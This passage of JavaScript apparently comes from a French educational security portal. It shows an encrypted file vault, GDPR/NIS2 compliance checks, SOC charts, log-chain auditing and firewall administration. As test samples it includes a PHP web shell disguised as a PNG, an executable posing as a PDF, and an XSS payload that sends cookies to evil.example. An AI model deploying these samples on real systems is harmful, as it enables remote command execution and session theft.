    if (suspicious && st.soar.enabled && st.soar.quarantine) {
      m.quarantined = true; Store.set('cp_vault', meta);
      await logEvent('SOAR_QUARANTINE', { user: 'SOAR', msg: 'Fichier « ' + m.name + ' » mis en QUARANTAINE automatiquement (signature ' + rep.detectedType + ' incohérente)' });
      renderInspect(rep, '☣ Accepté (défense off) mais MIS EN QUARANTAINE par le SOAR.', 'block');
      toast('🤖 SOAR : fichier suspect placé en quarantaine.', 'warn', 7000);
    } else renderInspect(rep, suspicious ? '⚠ Fichier suspect stocké (aucune défense active).' : '✔ Fichier sain : chiffré AES-GCM et stocké.', suspicious ? 'block' : 'okay');
    renderVaultList();
  }
  function renderVaultList() {
    const admin = role() === 'ADMIN', files = listFiles().slice().reverse();
    $('#vaultList').innerHTML = files.length ? '<div class="table-wrap"><table class="table"><thead><tr><th>Nom</th>' + (admin ? '<th>Propriétaire</th>' : '') + '<th>Taille</th><th>Type</th><th>SHA-256 (clair)</th><th>Chiffrement</th><th></th></tr></thead><tbody>' +
      files.map((f) => '<tr><td class="wrap">' + esc(f.name) + (f.quarantined ? ' <span class="pill pill-bad">QUARANTAINE</span>' : '') + (f.suspicious && !f.quarantined ? ' <span class="pill pill-warn">suspect</span>' : '') + '</td>' + (admin ? '<td>' + esc(f.owner) + '</td>' : '') +
        '<td>' + fmtSize(f.size) + '</td><td>' + esc(f.type) + '</td><td class="mono small" title="' + esc(f.sha256) + '">' + esc(f.sha256.slice(0, 16)) + '…</td><td class="small">' + esc(f.alg) + '</td><td style="white-space:nowrap">' +
        '<button class="btn btn-sm" type="button" data-act="dl" data-id="' + esc(f.id) + '">⬇</button> ' + (admin && f.quarantined ? '<button class="btn btn-sm" type="button" data-act="release" data-id="' + esc(f.id) + '">Libérer</button> ' : '') +
        '<button class="btn btn-sm btn-danger" type="button" data-act="rm" data-id="' + esc(f.id) + '">🗑</button></td></tr>').join('') + '</tbody></table></div>' : '<p class="hint">Aucun fichier dans le coffre.</p>';
  }
  function renderVault() { $('#vaultListTitle').textContent = role() === 'ADMIN' ? 'Tous les fichiers (métadonnées — contenu illisible pour l\'admin)' : 'Mes fichiers chiffrés'; renderVaultList(); }
  async function vaultAction(act, id) {
    if (!(await validateSession())) return;
    const meta = getVault(), m = meta.find((x) => x.id === id); if (!m) return;
    const own = m.ownerId === state.session.user.id, admin = role() === 'ADMIN';
    if (act === 'dl') {
      if (!own) return toast('Seul le propriétaire peut déchiffrer ce fichier (clé dérivée de son mot de passe).', 'warn');
      if (m.quarantined) return toast('Fichier en quarantaine : téléchargement interdit.', 'bad');
      try {
        const bytes = await S.decrypt(state.vaultKey, Store.get('cp_vf_' + id));
        if ((await S.sha256Hex(bytes)) !== m.sha256) throw new Error('Empreinte SHA-256 différente de l\'originale.');
        download(m.name, 'application/octet-stream', bytes); await logEvent('FILE_DOWNLOAD', { msg: m.name + ' déchiffré, intégrité SHA-256 vérifiée' }); toast('Fichier déchiffré — intégrité SHA-256 vérifiée ✔', 'ok');
      } catch (err) { await logEvent('FILE_INTEGRITY_FAIL', { msg: 'Échec de déchiffrement/intégrité sur ' + m.name + ' : ' + err.message }); toast('✖ ' + err.message, 'bad', 8000); }
    } else if (act === 'rm') {
      if (!own && !admin) return requireRole('ADMIN');
      Store.del('cp_vf_' + id); Store.set('cp_vault', meta.filter((x) => x.id !== id)); await logEvent('FILE_DELETE', { msg: m.name + ' supprimé' }); renderVaultList();
    } else if (act === 'release') {
      if (!requireRole('ADMIN')) return; m.quarantined = false; Store.set('cp_vault', meta); await logEvent('ADMIN_ACTION', { msg: 'Quarantaine levée pour ' + m.name }); renderVaultList();
    }
  }
  function makeTestFile(kind) {
    const te = (s) => new TextEncoder().encode(s);
    if (kind === 'valid-pdf') return new File([te('%PDF-1.4\n1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj\n2 0 obj<</Type/Pages/Count 0/Kids[]>>endobj\ntrailer<</Root 1 0 R>>\n%%EOF\n')], 'rapport_incident.pdf', { type: 'application/pdf' });
    if (kind === 'valid-png') return new File([S.U.fromB64('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==')], 'capture.png', { type: 'image/png' });
    if (kind === 'fake-pdf') { const b = new Uint8Array(1200); b.set([0x4D, 0x5A, 0x90, 0x00, 0x03, 0, 0, 0, 4, 0, 0, 0, 0xFF, 0xFF]); b.set(te('This program cannot be run in DOS mode.'), 64); return new File([b], 'facture_2026.pdf', { type: 'application/pdf' }); }
    if (kind === 'php-png') return new File([te('<?php system($_GET["cmd"]); ?>')], 'logo.png', { type: 'image/png' });
    return new File([S.U.random(8192)], 'rapport_confidentiel.txt', { type: 'text/plain' });
  }

  /* ------------------------------------------------------------------ */
  /* Conformité RGPD / NIS2                                             */
  /* ------------------------------------------------------------------ */
  function renderRgpd() {
    const me = getUsers().find((u) => u.id === state.session.user.id), st = settings();
    $('#consentInfo').innerHTML = me && me.consent ? 'Consentement explicite enregistré le <b>' + esc(fmtDT(me.consent.ts)) + '</b> (politique v' + esc(me.consent.version) + ').' : 'Aucun consentement enregistré.';
    const items = [
      ['Analyse de risques & politique de sécurité', true, 'README + registre des traitements'],
      ['Gestion des incidents (SIEM + SOAR)', st.soar.enabled, st.soar.enabled ? 'Détection, journal chaîné, réponse automatisée' : 'SOAR désactivé'],
      ['Chiffrement & cryptographie', S.hasSubtle ? true : 'warn', S.hasSubtle ? 'AES-GCM 256, PBKDF2, ECDSA' : 'Mode de repli JS (ouvrir en HTTPS)'],
      ['Contrôle d\'accès & authentification multifacteur', st.mode.twofa && st.mode.bruteforce, 'RBAC, TOTP, anti brute-force'],
      ['Intégrité et journalisation', state.lastAudit ? state.lastAudit.ok : 'warn', state.lastAudit ? (state.lastAudit.ok ? 'Dernier audit de chaîne : OK' : 'Chaîne rompue !') : 'Aucun audit de chaîne exécuté (SOC → Auditer)'],
      ['Sécurité du transport (HTTPS)', location.protocol === 'https:' ? true : (location.protocol === 'file:' ? 'warn' : false), location.protocol],
      ['Sécurité de la chaîne d\'approvisionnement', 'warn', 'Seul Tailwind (CDN) est externe — ajouter SRI/hébergement local'],
      ['Continuité / sauvegarde', 'warn', 'Export JSON/CSV disponibles ; pas de sauvegarde externe'],
      ['Notification des incidents (24 h / 72 h)', true, 'Procédure : pré-alerte 24 h, notification 72 h, rapport final 1 mois']
    ];
    const score = items.reduce((s, x) => s + (x[1] === true ? 1 : (x[1] === 'warn' ? 0.5 : 0)), 0);
    $('#nis2Score').textContent = Math.round(score / items.length * 100) + ' %';
    $('#nis2List').innerHTML = items.map((x) => '<li><span><b>' + esc(x[0]) + '</b><br><span class="hint">' + esc(x[2]) + '</span></span>' + (x[1] === true ? '<span class="pill pill-ok">CONFORME</span>' : (x[1] === 'warn' ? '<span class="pill pill-warn">PARTIEL</span>' : '<span class="pill pill-bad">NON CONFORME</span>')) + '</li>').join('');
  }
  async function exportMine() {
    const s = state.session, me = getUsers().find((u) => u.id === s.user.id); if (!me) return;
    const data = {
      exporte_le: new Date().toISOString(), profil: { id: me.id, email: me.email, nom: me.name, role: me.role, cree_le: me.created, consentement: me.consent, double_authentification: true },
      tickets: getTickets().filter((t) => t.ownerId === me.id), fichiers_metadonnees: getVault().filter((f) => f.ownerId === me.id), journal_securite: getLogs().filter((l) => l.user === me.email)
    };
    download('mes_donnees_cyberportal.json', 'application/json', JSON.stringify(data, null, 2));
    await logEvent('GDPR_EXPORT', { msg: 'Export de portabilité (art. 20) généré' });
  }
  async function eraseUser(userId, self) {
    const users = getUsers(), u = users.find((x) => x.id === userId); if (!u) return false;
    if (u.role === 'ADMIN' && users.filter((x) => x.role === 'ADMIN').length <= 1) { toast('Impossible : dernier administrateur.', 'bad'); return false; }
    getVault().filter((f) => f.ownerId === u.id).forEach((f) => Store.del('cp_vf_' + f.id));
    Store.set('cp_vault', getVault().filter((f) => f.ownerId !== u.id));
    Store.set('cp_tickets', getTickets().filter((t) => t.ownerId !== u.id));
    saveUsers(users.filter((x) => x.id !== u.id));
    await logEvent('GDPR_ERASURE', { user: u.email, msg: 'Effacement complet (art. 17) : compte, tickets, fichiers chiffrés. Journaux de sécurité conservés (intérêt légitime).' });
    if (self) await endSession('Vos données ont été définitivement effacées.', 'SESSION_END', 'Session fermée après effacement');
    return true;
  }

  /* ------------------------------------------------------------------ */
  /* SOC : statistiques, graphiques Canvas, journal                     */
  /* ------------------------------------------------------------------ */
  const cssv = (n) => getComputedStyle(document.documentElement).getPropertyValue(n).trim();
  function prepCanvas(c) {
    const dpr = window.devicePixelRatio || 1, w = c.clientWidth, h = c.clientHeight; if (!w || !h) return null;
    c.width = Math.round(w * dpr); c.height = Math.round(h * dpr);
    const ctx = c.getContext('2d'); ctx.setTransform(dpr, 0, 0, dpr, 0, 0); ctx.clearRect(0, 0, w, h); return { ctx, w, h };
  }
  function drawGauge(value) {
    const p = prepCanvas($('#gaugeThreat')); if (!p) return; const { ctx, w, h } = p;
    const cx = w / 2, cy = h - 22, r = Math.min(w / 2 - 20, h - 40);
    ctx.lineWidth = 16; ctx.lineCap = 'butt';
    [['--low', 0, .25], ['--medium', .25, .5], ['--high', .5, .75], ['--critical', .75, 1]].forEach(([c, a, b]) => { ctx.beginPath(); ctx.strokeStyle = cssv(c); ctx.arc(cx, cy, r, Math.PI * (1 + a), Math.PI * (1 + b)); ctx.stroke(); });
    const ang = Math.PI * (1 + value / 100);
    ctx.strokeStyle = cssv('--text'); ctx.lineWidth = 3; ctx.beginPath(); ctx.moveTo(cx, cy); ctx.lineTo(cx + Math.cos(ang) * (r - 10), cy + Math.sin(ang) * (r - 10)); ctx.stroke();
    ctx.fillStyle = cssv('--text'); ctx.beginPath(); ctx.arc(cx, cy, 6, 0, Math.PI * 2); ctx.fill();
    ctx.font = 'bold 24px sans-serif'; ctx.textAlign = 'center'; ctx.fillText(String(Math.round(value)), cx, cy - r / 2.4);
  }
  function drawDonut(data) {
    const p = prepCanvas($('#chartCats')); if (!p) return; const { ctx, w, h } = p;
    const total = data.reduce((s, d) => s + d.value, 0);
    ctx.font = '13px sans-serif'; ctx.fillStyle = cssv('--muted'); ctx.textAlign = 'center';
    if (!total) { ctx.fillText('Aucune attaque détectée', w / 2, h / 2); return; }
    const r = Math.min(h / 2 - 14, w * 0.3), cx = r + 18, cy = h / 2; let a0 = -Math.PI / 2;
    ctx.lineWidth = r * 0.42;
    data.forEach((d) => { const a1 = a0 + d.value / total * Math.PI * 2; ctx.beginPath(); ctx.strokeStyle = d.color; ctx.arc(cx, cy, r * 0.79, a0, a1); ctx.stroke(); a0 = a1; });
    ctx.fillStyle = cssv('--text'); ctx.font = 'bold 22px sans-serif'; ctx.fillText(String(total), cx, cy + 4); ctx.font = '11px sans-serif'; ctx.fillStyle = cssv('--muted'); ctx.fillText('événements', cx, cy + 20);
    ctx.textAlign = 'left'; ctx.font = '12px sans-serif';
    data.forEach((d, i) => { const y = 24 + i * 22; ctx.fillStyle = d.color; ctx.fillRect(cx + r + 24, y - 9, 10, 10); ctx.fillStyle = cssv('--text'); ctx.fillText(d.label + ' (' + d.value + ')', cx + r + 40, y); });
  }
  function drawBars(buckets) {
    const p = prepCanvas($('#chartLogins')); if (!p) return; const { ctx, w, h } = p;
    const L = 30, B = 24, T = 10, R = 6, max = Math.max(3, ...buckets.map((b) => Math.max(b.ok, b.blocked)));
    ctx.strokeStyle = cssv('--border'); ctx.fillStyle = cssv('--muted'); ctx.font = '10px sans-serif'; ctx.textAlign = 'right'; ctx.lineWidth = 1;
    for (let i = 0; i <= 4; i++) { const y = T + (h - T - B) * (1 - i / 4); ctx.beginPath(); ctx.moveTo(L, y); ctx.lineTo(w - R, y); ctx.stroke(); ctx.fillText(String(Math.round(max * i / 4)), L - 4, y + 3); }
    const gw = (w - L - R) / buckets.length, bw = Math.max(3, gw * 0.34);
    buckets.forEach((b, i) => {
      const x = L + i * gw + gw * 0.12, hh = (h - T - B);
      ctx.fillStyle = cssv('--accent2'); ctx.fillRect(x, T + hh * (1 - b.ok / max), bw, hh * b.ok / max);
      ctx.fillStyle = cssv('--critical'); ctx.fillRect(x + bw + 2, T + hh * (1 - b.blocked / max), bw, hh * b.blocked / max);
      if (i % 2 === 1 || buckets.length < 7) { ctx.fillStyle = cssv('--muted'); ctx.textAlign = 'center'; ctx.fillText(b.label, x + bw, h - 8); }
    });
  }
  function socStats(logs) {
    const now = Date.now(), groups = {}, buckets = [];
    for (let i = 11; i >= 0; i--) buckets.push({ ok: 0, blocked: 0, label: new Date(now - i * 300000).toLocaleTimeString('fr-FR', { hour: '2-digit', minute: '2-digit' }) });
    let threat = 0, crit24 = 0, blocked = 0, okc = 0;
    logs.forEach((l) => {
      const def = EVENTS[l.event] || {}, age = now - Date.parse(l.ts);
      if (def.g) groups[def.g] = (groups[def.g] || 0) + 1;
      if (age < 1800000) threat += SEV_WEIGHT[l.severity] || 0;
      if (l.severity === 'CRITICAL' && age < 86400000) crit24++;
      const k = Math.floor(age / 300000);
      if (def.ok) { okc++; if (k < 12) buckets[11 - k].ok++; }
      if (def.b) { blocked++; if (k < 12) buckets[11 - k].blocked++; }
    });
    return { groups, buckets, threat: Math.min(100, threat * 100 / 60), crit24, blocked, okc };
  }
  function renderSoc() { renderSocData(); }
  function renderSocData() {
    if (state.route !== 'soc') return;
    const logs = getLogs(), st = socStats(logs), s = settings();
    const chain = state.lastAudit;
    $('#socKpis').innerHTML = '<div class="kpi"><b>' + logs.length + '</b><span>événements journalisés</span></div><div class="kpi ' + (st.crit24 ? 'crit' : 'good') + '"><b>' + st.crit24 + '</b><span>CRITICAL (24 h)</span></div>' +
      '<div class="kpi good"><b>' + st.okc + '</b><span>connexions réussies</span></div><div class="kpi warn"><b>' + st.blocked + '</b><span>tentatives bloquées</span></div><div class="kpi"><b>' + s.blacklist.length + '</b><span>IP en liste noire</span></div>' +
      '<div class="kpi ' + (chain ? (chain.ok ? 'good' : 'crit') : '') + '"><b>' + (chain ? (chain.ok ? 'INTACTE' : 'ROMPUE') : '—') + '</b><span>chaîne SHA-256</span></div>';
    drawGauge(st.threat);
    const lvl = st.threat < 25 ? 'Faible' : (st.threat < 50 ? 'Modéré' : (st.threat < 75 ? 'Élevé' : 'CRITIQUE'));
    $('#gaugeLabel').textContent = 'Niveau ' + lvl + ' (activité pondérée sur 30 min)';
    const colors = ['--critical', '--high', '--medium', '--info', '--accent', '--accent2'];
    drawDonut(Object.keys(st.groups).sort((a, b) => st.groups[b] - st.groups[a]).map((k, i) => ({ label: k, value: st.groups[k], color: cssv(colors[i % colors.length]) })));
    drawBars(st.buckets);
    // MITRE
    const tech = {};
    logs.forEach((l) => { if (l.technique && l.technique !== '—' && l.technique !== 'SOAR') { const x = tech[l.technique] = tech[l.technique] || { n: (EVENTS[l.event] || {}).n || l.event, c: 0, s: 'INFO' }; x.c++; if (SEV_ORDER[l.severity] > SEV_ORDER[x.s]) x.s = l.severity; if (l.severity !== 'INFO') x.n = (EVENTS[l.event] || {}).n || x.n; } });
    $('#mitreGrid').innerHTML = Object.keys(tech).length ? Object.keys(tech).sort().map((k) => '<div class="mitre-tile sev-' + tech[k].s + '"><em>' + tech[k].c + '</em><b>' + esc(k) + '</b><span>' + esc(tech[k].n) + '</span></div>').join('') : '<p class="hint">Aucune technique observée.</p>';
    renderLogTable(logs);
  }
  function filteredLogs(logs) {
    const sev = $('#logSev').value, q = $('#logSearch').value.trim().toLowerCase();
    return logs.filter((l) => (!sev || l.severity === sev) && (!q || [l.ip, l.event, l.user, l.technique, l.msg].join(' ').toLowerCase().includes(q)));
  }
  function renderLogTable(logs) {
    logs = logs || getLogs(); const f = filteredLogs(logs); const shown = f.slice(-200).reverse();
    $('#logCount').textContent = f.length + ' / ' + logs.length;
    $('#logBody').innerHTML = shown.map((l) => '<tr class="clickable" data-log="' + esc(l.id) + '"><td>' + esc(l.id) + '</td><td class="mono small">' + esc(l.ts) + '</td><td>' + sevBadge(l.severity) + '</td><td>' + (l.technique && l.technique !== '—' ? '<span class="mitre">' + esc(l.technique) + '</span>' : '—') + '</td><td class="mono small">' + esc(l.event) + '</td><td>' + esc(l.user) + '</td><td class="mono small">' + esc(l.ip) + '</td><td class="wrap">' + esc(l.msg) + '</td><td class="mono small">' + esc(String(l.hash).slice(0, 10)) + '…</td></tr>').join('');
  }
  function showLogDetail(id) {
    const l = getLogs().find((x) => String(x.id) === String(id)); if (!l) return;
    Modal.open({ title: 'Événement #' + l.id + ' — ' + l.event, wide: true, html: '<div class="table-wrap"><table class="table"><tbody>' + [['Horodatage', l.ts], ['Criticité', l.severity], ['MITRE ATT&CK', l.technique], ['Utilisateur', l.user], ['IP source', l.ip], ['User-Agent', l.ua], ['Message', l.msg], ['prev_hash', l.prev], ['hash (SHA-256)', l.hash]].map((r) => '<tr><td>' + esc(r[0]) + '</td><td class="mono small wrap">' + esc(r[1]) + '</td></tr>').join('') + '</tbody></table></div>', actions: [{ label: 'Fermer', cls: 'btn-primary' }] });
  }
  async function auditChain() {
    const logs = getLogs(), meta = Store.get('cp_logs_meta', null);
    const res = await S.verifyChain(logs, meta);
    let anchor = '';
    if (res.ok) {
      if (!meta || !meta.sig) { res.ok = false; res.reason = 'Ancre de chaîne (métadonnées) absente'; res.index = logs.length; }
      else if (!S.U.timingSafeEqual(meta.sig, await S.hmacHex(state.keys, meta.head + '|' + meta.total))) { res.ok = false; res.reason = 'Signature HMAC de l\'ancre invalide'; res.index = logs.length; }
      else if (meta.head !== res.head) { res.ok = false; res.reason = 'Queue du journal tronquée (hash final ≠ ancre signée)'; res.index = logs.length; }
      else anchor = ' Ancre signée HMAC vérifiée.';
    }
    state.lastAudit = { ok: res.ok, ts: Date.now() };
    $('#auditOut').innerHTML = res.ok
      ? '<div class="alert alert-ok">✔ <b>Chaîne intègre</b> — ' + res.count + ' entrées vérifiées (SHA-256 de chaque entrée + lien prev_hash).' + anchor + '</div>'
      : '<div class="alert alert-bad">✖ <b>INTÉGRITÉ COMPROMISE</b> — rupture à l\'entrée n° ' + esc(logs[res.index] ? logs[res.index].id : '?') + ' (position ' + res.index + ') : ' + esc(res.reason) + '. Toute modification manuelle du localStorage est détectée.</div>';
    if (!res.ok) { const key = res.index + ':' + res.reason; if (!state.tamperSeen.has(key)) { state.tamperSeen.add(key); await logEvent('LOG_TAMPER', { msg: 'Audit : chaîne rompue à la position ' + res.index + ' — ' + res.reason }); } }
    renderSocData(); return res;
  }
  async function tamperLog() {
    if (!requireRole('ADMIN')) return;
    const logs = getLogs(); if (logs.length < 3) return toast('Journal trop court.', 'warn');
    const i = Math.max(1, Math.floor(logs.length / 2)); const before = logs[i].msg;
    logs[i].msg = (before + ' [ALTÉRÉ PAR ATTAQUANT]').slice(0, 300); Store.set('cp_logs', logs);
    toast('Entrée #' + logs[i].id + ' modifiée directement dans localStorage. Lancez l\'audit de la chaîne !', 'warn', 8000);
    renderLogTable();
  }
  function exportLogs(fmt) {
    const logs = getLogs();
    if (fmt === 'json') download('security_logs.json', 'application/json', JSON.stringify({ exported: new Date().toISOString(), chain_head: (Store.get('cp_logs_meta') || {}).head, logs }, null, 2));
    else download('security_logs.csv', 'text/csv;charset=utf-8', '\ufeff' + 'id,timestamp,ip,user_agent,event,mitre,severity,user,message,prev_hash,hash\n' + logs.map((l) => [l.id, l.ts, l.ip, l.ua, l.event, l.technique, l.severity, l.user, l.msg, l.prev, l.hash].map(S.csvCell).join(',')).join('\n'));
  }

  /* ------------------------------------------------------------------ */
  /* Administration                                                     */
  /* ------------------------------------------------------------------ */
  function renderAdmin() {
    const st = settings(), m = st.mode;
    $$('[data-defense]').forEach((c) => { c.checked = !!m[c.getAttribute('data-defense')]; });
    $('#masterToggle').checked = m.xss && m.bruteforce && m.magicbytes && m.twofa;
    $('#soarEnabled').checked = st.soar.enabled; $('#soarQuarantine').checked = st.soar.quarantine; $('#soarThreshold').value = st.soar.threshold;
    $('#fwPolicy').value = st.firewall.policy;
    $('#blBody').innerHTML = st.blacklist.length ? st.blacklist.map((b) => '<tr><td class="mono">' + esc(b.ip) + '</td><td class="small">' + esc(fmtDT(b.ts)) + '</td><td class="wrap small">' + esc(b.reason) + '</td><td><button class="btn btn-sm" type="button" data-act="unban" data-ip="' + esc(b.ip) + '">Débannir</button></td></tr>').join('') : '<tr><td colspan="4" class="hint">Liste noire vide.</td></tr>';
    $('#fwBody').innerHTML = st.firewall.rules.map((r, i) => '<tr><td>' + (i + 1) + '</td><td><input type="checkbox" data-act="fwtoggle" data-id="' + r.id + '"' + (r.enabled ? ' checked' : '') + ' aria-label="Activer la règle"></td><td><span class="pill ' + (r.action === 'ALLOW' ? 'pill-ok' : 'pill-bad') + '">' + esc(r.action) + '</span></td><td class="mono">' + esc(r.src) + '</td><td>' + esc(r.proto) + '</td><td class="mono">' + esc(r.port) + '</td><td class="wrap">' + esc(r.desc) + '</td><td style="white-space:nowrap"><button class="btn btn-sm" type="button" data-act="fwup" data-id="' + r.id + '">↑</button> <button class="btn btn-sm" type="button" data-act="fwdown" data-id="' + r.id + '">↓</button> <button class="btn btn-sm btn-danger" type="button" data-act="fwdel" data-id="' + r.id + '">✖</button></td></tr>').join('') || '<tr><td colspan="8" class="hint">Aucune règle (politique par défaut appliquée).</td></tr>';
    $('#userBody').innerHTML = getUsers().map((u) => {
      const locked = u.lockUntil && u.lockUntil > Date.now();
      return '<tr><td>' + esc(u.email) + '</td><td>' + esc(u.name) + '</td><td><span class="pill ' + (u.role === 'ADMIN' ? 'pill-warn' : 'pill-info') + '">' + esc(u.role) + '</span></td><td>' + (u.status === 'disabled' ? '<span class="pill pill-bad">désactivé</span>' : '<span class="pill pill-ok">actif</span>') + '</td><td>' + (u.failed || 0) + '</td><td>' + (locked ? '<span class="pill pill-bad">' + mmss(u.lockUntil - Date.now()) + '</span>' : '—') + '</td><td style="white-space:nowrap"><button class="btn btn-sm" type="button" data-act="unlock" data-id="' + esc(u.id) + '">Déverrouiller</button> <button class="btn btn-sm" type="button" data-act="toggleuser" data-id="' + esc(u.id) + '">' + (u.status === 'disabled' ? 'Activer' : 'Désactiver') + '</button> <button class="btn btn-sm btn-danger" type="button" data-act="eraseuser" data-id="' + esc(u.id) + '">Effacer</button></td></tr>';
    }).join('');
  }
  async function setDefense(name, val) {
    if (!requireRole('ADMIN')) return renderAdmin();
    const st = settings(); if (st.mode[name] === val) return;
    st.mode[name] = val; saveSettings();
    await logEvent('MODE_CHANGE', { sev: val ? 'INFO' : 'HIGH', msg: 'Défense « ' + name + ' » ' + (val ? 'ACTIVÉE' : 'DÉSACTIVÉE') + ' par ' + state.session.user.email });
    updateBanners();
  }
  async function fwSave(candidate, msgEl, okText) {
    // garde-fou : l'administrateur ne doit pas se couper l'accès (HTTPS depuis sa propre IP)
    if (evalFirewall(state.ip, 443, 'TCP', candidate).action !== 'ALLOW') { setMsg(msgEl, '⛔ Modification refusée : elle bloquerait votre propre accès (' + state.ip + ' → 443/TCP).', 'bad'); return false; }
    settings().firewall = candidate; saveSettings(); await logEvent('FIREWALL_CHANGE', { msg: okText }); setMsg(msgEl, okText, 'ok'); renderAdmin(); return true;
  }
  async function onFwAdd(e) {
    e.preventDefault(); const msg = $('#fwMsg');
    if (!requireRole('ADMIN')) return; if (!checkCsrf(e.target)) return;
    const src = $('#fwSrc').value.trim(), port = $('#fwPort').value.trim(), desc = S.cleanInput($('#fwDesc').value, 80);
    if (!N.validSource(src)) return setMsg(msg, 'Source invalide (any, 1.2.3.4 ou 10.0.0.0/8).', 'bad');
    if (!validPort(port)) return setMsg(msg, 'Port invalide (*, 443 ou 1000-2000).', 'bad');
    const fw = JSON.parse(JSON.stringify(settings().firewall));
    fw.rules.unshift({ id: fw.rules.reduce((m, r) => Math.max(m, r.id), 0) + 1, enabled: true, action: $('#fwAction').value, src, proto: $('#fwProto').value, port, desc: desc || '—' });
    await fwSave(fw, msg, 'Règle ajoutée en tête de liste : ' + $('#fwAction').value + ' ' + src + ' → ' + port);
  }
  async function adminAction(act, el) {
    if (!(await validateSession()) || !requireRole('ADMIN')) return;
    const id = el.getAttribute('data-id'), msg = $('#fwMsg'), st = settings();
    if (act.indexOf('fw') === 0) {
      const fw = JSON.parse(JSON.stringify(st.firewall)); const i = fw.rules.findIndex((r) => String(r.id) === id); if (i < 0) return;
      if (act === 'fwtoggle') { fw.rules[i].enabled = el.checked; await fwSave(fw, msg, 'Règle #' + id + (el.checked ? ' activée' : ' désactivée')); }
      if (act === 'fwdel') { fw.rules.splice(i, 1); await fwSave(fw, msg, 'Règle #' + id + ' supprimée'); }
      if (act === 'fwup' && i > 0) { [fw.rules[i - 1], fw.rules[i]] = [fw.rules[i], fw.rules[i - 1]]; await fwSave(fw, msg, 'Règle #' + id + ' remontée'); }
      if (act === 'fwdown' && i < fw.rules.length - 1) { [fw.rules[i + 1], fw.rules[i]] = [fw.rules[i], fw.rules[i + 1]]; await fwSave(fw, msg, 'Règle #' + id + ' descendue'); }
      renderAdmin(); return;
    }
    if (act === 'unban') { const ip = el.getAttribute('data-ip'); st.blacklist = st.blacklist.filter((b) => b.ip !== ip); st.soarFrom[ip] = Date.now(); st.ipFails[ip] = 0; saveSettings(); await logEvent('ADMIN_ACTION', { msg: 'IP ' + ip + ' retirée de la liste noire' }); renderAdmin(); return; }
    const users = getUsers(), u = users.find((x) => x.id === id); if (!u) return;
    if (act === 'unlock') { u.failed = 0; u.lockUntil = 0; saveUsers(users); await logEvent('ADMIN_ACTION', { msg: 'Compte ' + u.email + ' déverrouillé' }); }
    else if (act === 'toggleuser') {
      if (u.id === state.session.user.id) return toast('Vous ne pouvez pas désactiver votre propre compte.', 'warn');
      u.status = u.status === 'disabled' ? 'active' : 'disabled'; saveUsers(users); await logEvent('ADMIN_ACTION', { msg: 'Compte ' + u.email + ' → ' + u.status });
    } else if (act === 'eraseuser') {
      if (u.id === state.session.user.id) return toast('Utilisez « Effacer mes données » dans Conformité pour votre propre compte.', 'warn');
      if (await Modal.confirm({ title: 'Effacement RGPD', message: 'Effacer définitivement <b>' + esc(u.email) + '</b>, ses tickets et ses fichiers chiffrés ?', danger: true, confirmText: 'Effacer' })) await eraseUser(u.id, false);
    }
    renderAdmin();
  }
  async function simulateBurst() {
    if (!requireRole('ADMIN')) return;
    const st = settings(), ip = '198.51.100.66';
    if (!st.soar.enabled) return toast('Le SOAR est désactivé : activez-le pour la démonstration.', 'warn');
    if (st.blacklist.some((b) => b.ip === ip)) return toast('198.51.100.66 est déjà en liste noire : débannissez-la pour rejouer la démo.', 'warn');
    $('#btnBurst').disabled = true;
    toast('💥 Rafale d\'attaques XSS simulée depuis ' + ip + '…', 'warn');
    for (let i = 0; i < st.soar.threshold; i++) { await logEvent('XSS_ATTEMPT', { ip, user: 'attaquant-externe', msg: '[SIMULATION] Charge XSS n°' + (i + 1) + ' : <script>fetch("//evil.example/?c="+document.cookie)</script>' }); await sleep(160); }
    $('#btnBurst').disabled = false; renderAdmin();
  }
  async function factoryReset() {
    if (!requireRole('ADMIN')) return;
    const ok = await Modal.confirm({ title: '♻️ Réinitialisation d\'usine', danger: true, confirmText: 'Tout réinitialiser', requireText: 'RESET', message: 'Cette action <b>purge toute la base locale</b> (utilisateurs, tickets, coffre-fort, journaux, clés, règles) puis régénère les comptes par défaut. Vous serez déconnecté.' });
    if (!ok) return;
    Store.purge(); state.settings = null; state.keys = null; state.session = null; state.vaultKey = null; state.lastAudit = null;
    state.tamperSeen.clear(); state.xssSeen.clear(); state.lockWatch = null; state.locked = false; logQueue = Promise.resolve();
    $('#lockScreen').classList.add('hidden'); $$('.modal-backdrop').forEach((m) => m.remove());
    await initDB(true);
    await logEvent('FACTORY_RESET', { user: 'system', msg: 'Base purgée et régénérée (comptes par défaut recréés, nouvelles clés de signature)' });
    updateBanners(); updateShell(); state.flash = '♻️ Réinitialisation terminée : comptes de démonstration régénérés.'; go('login'); toast('Factory reset effectué.', 'ok');
  }
  async function runSelfTest() {
    const out = $('#selfTestOut'); out.innerHTML = '<p class="hint">Exécution…</p>';
    const res = await S.selfTest();
    out.innerHTML = '<div class="table-wrap" style="margin-top:10px"><table class="table"><tbody>' + res.map((r) => '<tr><td>' + esc(r.name) + '</td><td class="small">' + esc(r.detail) + '</td><td>' + (r.ok ? '<span class="pill pill-ok">PASS</span>' : '<span class="pill pill-bad">FAIL</span>') + '</td></tr>').join('') + '</tbody></table></div><p class="hint">' + res.filter((r) => r.ok).length + ' / ' + res.length + ' tests réussis.</p>';
  }

  /* ------------------------------------------------------------------ */
  /* Horloge 1 s : TOTP, compte à rebours, inactivité                   */
  /* ------------------------------------------------------------------ */
  function tick() {
    const now = Date.now(), sp = (c) => c.slice(0, 3) + ' ' + c.slice(3);
    if (!$('#view-login').hidden) updateJury();
    updateLockBox();
    const dc = $('#dashCode');
    if (dc && state.mySecret) { dc.textContent = sp(S.totp(state.mySecret)); const rem = S.totpRemaining(), b = $('#dashBar'); b.classList.toggle('low', rem <= 5); $('i', b).style.width = (rem / 30 * 100) + '%'; }
    const rc = $('#regModalCode'); if (rc) rc.textContent = sp(S.totp(rc.getAttribute('data-secret')));
    if (state.session && !state.locked) {
      const remain = IDLE_MS - (now - state.last), t = $('#sessionTimer');
      t.textContent = '⏱ ' + mmss(remain); t.className = 'chip ' + (remain < 60000 ? 'bad' : 'ok');
      if (remain <= 0) lockSession();
    }
    if (state.pending && now > state.pending.exp) { state.pending = null; showMfa(false); setMsg($('#loginMsg'), 'Étape 2FA expirée.', 'warn'); }
  }

  /* ------------------------------------------------------------------ */
  /* Câblage des événements                                             */
  /* ------------------------------------------------------------------ */
  function bindUI() {
